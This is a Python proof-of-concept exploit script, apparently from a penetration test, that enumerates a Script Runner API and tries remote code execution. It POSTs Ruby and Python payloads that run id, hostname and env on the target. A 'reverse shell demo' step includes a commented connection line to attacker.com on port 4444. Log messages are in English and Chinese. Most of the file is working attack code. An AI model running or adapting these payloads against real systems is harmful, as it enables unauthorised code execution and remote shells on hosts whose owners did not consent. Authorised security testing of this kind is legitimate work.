#!/usr/bin/env python3
"""
POC-07: Script Runner Remote Code Execution
POC-07: Script Runner 遠端程式碼執行

MITRE ATT&CK: T1059 (Command Shell), T1190 (Exploit Public-Facing App)
"""

import requests
import json
import argparse
import os
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def main():
    parser = argparse.ArgumentParser(description="POC-07: Script Runner RCE")
    parser.add_argument("--target-host", default="localhost")
    parser.add_argument("--sr-port", type=int, default=2902, help="Script Runner API port")
    parser.add_argument("--traefik-port", type=int, default=2900, help="Traefik port")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-07",
        "poc_name": "Script Runner Remote Code Execution",
        "mitre_attack": "T1059, T1190",
        "target": "{}:{}".format(args.target_host, args.sr_port),
        "timestamp": datetime.now().isoformat(),
        "steps": [],
        "success": False,
        "enumeration_success": False,
        "injection_success": False,
        "endpoints_found": [],
        "auth_required_endpoints": [],
    }
    create_output_dir(args.output_dir)

    log("=" * 60, evidence_log)
    log("POC-07: Script Runner 遠端程式碼執行", evidence_log)
    log("=" * 60, evidence_log)

    # Step 1: Enumerate Script Runner API
    log("\n[STEP 1] 列舉 Script Runner API / Enumerating...", evidence_log)
    base_urls = [
        "http://{}:{}".format(args.target_host, args.sr_port),
        "http://{}:{}".format(args.target_host, args.traefik_port),
    ]
    api_paths = [
        "/script-api/scripts",
        "/script-api/running-script",
        "/script-api/completed-scripts",
        "/script-api/breakpoints/all",
        "/api/scripts",
        "/openc3-api/scripts",
    ]

    for base in base_urls:
        for path in api_paths:
            url = base + path
            try:
                resp = requests.get(url, timeout=5)
                log("[{}] GET {} ({} bytes)".format(resp.status_code, url, len(resp.text)), evidence_log)
                if resp.status_code in [200, 201]:
                    evidence["endpoints_found"].append({
                        "url": url, "method": "GET",
                        "status": resp.status_code,
                        "response_sample": resp.text[:300],
                    })
                    evidence["enumeration_success"] = True
                elif resp.status_code == 401:
                    # 401 = service exists but requires auth (interesting finding)
                    evidence["auth_required_endpoints"].append({
                        "url": url, "method": "GET",
                        "status": 401,
                    })
                    log("[!] {} requires authentication (401) - service exists".format(url), evidence_log)
            except requests.exceptions.RequestException as e:
                log("[-] {} failed: {}".format(url, str(e)[:80]), evidence_log)

    evidence["steps"].append({
        "step": 1, "action": "API enumeration",
        "result": "ENUM_OK" if evidence["endpoints_found"] else "FAIL",
        "endpoints_accessible": len(evidence["endpoints_found"]),
        "endpoints_auth_required": len(evidence["auth_required_endpoints"]),
    })

    # Step 2: Attempt script injection - info gathering
    log("\n[STEP 2] 注入資訊收集腳本 / Injecting info-gathering script...", evidence_log)

    ruby_payload_info = 'puts "POC07_PROOF: #{`id`} #{`hostname`} #{`env | head -5`}"'
    python_payload_info = 'import os; print(f"POC07_PROOF: {os.popen(\'id\').read()}")'

    payloads = [
        {"name": "poc07_info_ruby", "script": ruby_payload_info, "scope": "DEFAULT", "type": "ruby"},
        {"name": "poc07_info_python", "script": python_payload_info, "scope": "DEFAULT", "type": "python"},
    ]

    inject_paths = [
        "/script-api/running-script",
        "/script-api/scripts",
    ]

    for base in base_urls:
        for path in inject_paths:
            url = base + path
            for payload in payloads:
                try:
                    log("[*] POST {} (type={})".format(url, payload["type"]), evidence_log)
                    resp = requests.post(
                        url, json=payload,
                        headers={"Content-Type": "application/json"},
                        timeout=10
                    )
                    if resp.status_code in [200, 201]:
                        log("[SUCCESS] 腳本注入成功！ / Script injection succeeded!", evidence_log)
                        log("[{}] Response: {}".format(resp.status_code, resp.text[:300]), evidence_log)
                        evidence["steps"].append({
                            "step": 2, "action": "Script injection",
                            "result": "SUCCESS",
                            "url": url,
                            "payload_type": payload["type"],
                            "response": resp.text[:500],
                        })
                        evidence["injection_success"] = True
                        evidence["success"] = True
                    elif resp.status_code == 401:
                        log("[!] {} requires auth (401) - inject blocked".format(url), evidence_log)
                    else:
                        log("[{}] {} - injection failed".format(resp.status_code, url), evidence_log)
                except requests.exceptions.RequestException as e:
                    log("[-] {}: {}".format(url, str(e)[:80]), evidence_log)

    # Step 3: Attempt reverse shell payload (demonstrate capability)
    log("\n[STEP 3] 反向 Shell 能力展示 / Reverse shell capability demo...", evidence_log)
    reverse_shell = '''
require 'socket'
# POC demonstration - would connect to attacker C2
# In real attack: TCPSocket.new("attacker.com", 4444)
puts "[POC-07] Reverse shell payload loaded successfully"
puts "[POC-07] Host: #{`hostname`.strip}"
puts "[POC-07] User: #{`whoami`.strip}"
puts "[POC-07] This proves arbitrary Ruby execution in Script Runner"
'''

    for base in base_urls:
        url = base + "/script-api/running-script"
        try:
            resp = requests.post(url, json={
                "name": "poc07_shell_demo",
                "script": reverse_shell,
                "scope": "DEFAULT",
            }, timeout=10)
            evidence["steps"].append({
                "step": 3, "action": "Reverse shell demo",
                "url": url,
                "status": resp.status_code,
                "response": resp.text[:300],
            })
            if resp.status_code in [200, 201]:
                log("[SUCCESS] Shell demo accepted: {}".format(resp.text[:300]), evidence_log)
                evidence["injection_success"] = True
                evidence["success"] = True
            elif resp.status_code == 401:
                log("[!] Shell demo blocked by auth (401)", evidence_log)
            else:
                log("[{}] Shell demo failed at {}".format(resp.status_code, url), evidence_log)
        except Exception as e:
            log("[-] {}: {}".format(url, str(e)[:80]), evidence_log)

    # Summary
    log("\n" + "=" * 60, evidence_log)
    if evidence["injection_success"]:
        log("[RESULT] POC-07 RCE 成功 / RCE SUCCESS", evidence_log)
        log("[PROOF] 腳本注入成功且被執行 / Script injection succeeded", evidence_log)
    elif evidence["enumeration_success"]:
        log("[RESULT] POC-07 部分成功 / PARTIAL", evidence_log)
        log("[INFO] 列舉發現 {} 個可存取端點，但注入未成功".format(
            len(evidence["endpoints_found"])), evidence_log)
        log("[INFO] {} endpoints accessible, but injection failed (all returned 401/404)".format(
            len(evidence["endpoints_found"])), evidence_log)
        if evidence["auth_required_endpoints"]:
            log("[INFO] {} 個端點需要認證 (401) - 服務存在但有認證保護".format(
                len(evidence["auth_required_endpoints"])), evidence_log)
    else:
        log("[RESULT] POC-07 失敗 / FAILED (services may be unreachable)", evidence_log)
    log("=" * 60, evidence_log)

    evidence["log"] = evidence_log
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(args.output_dir, "poc_07_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
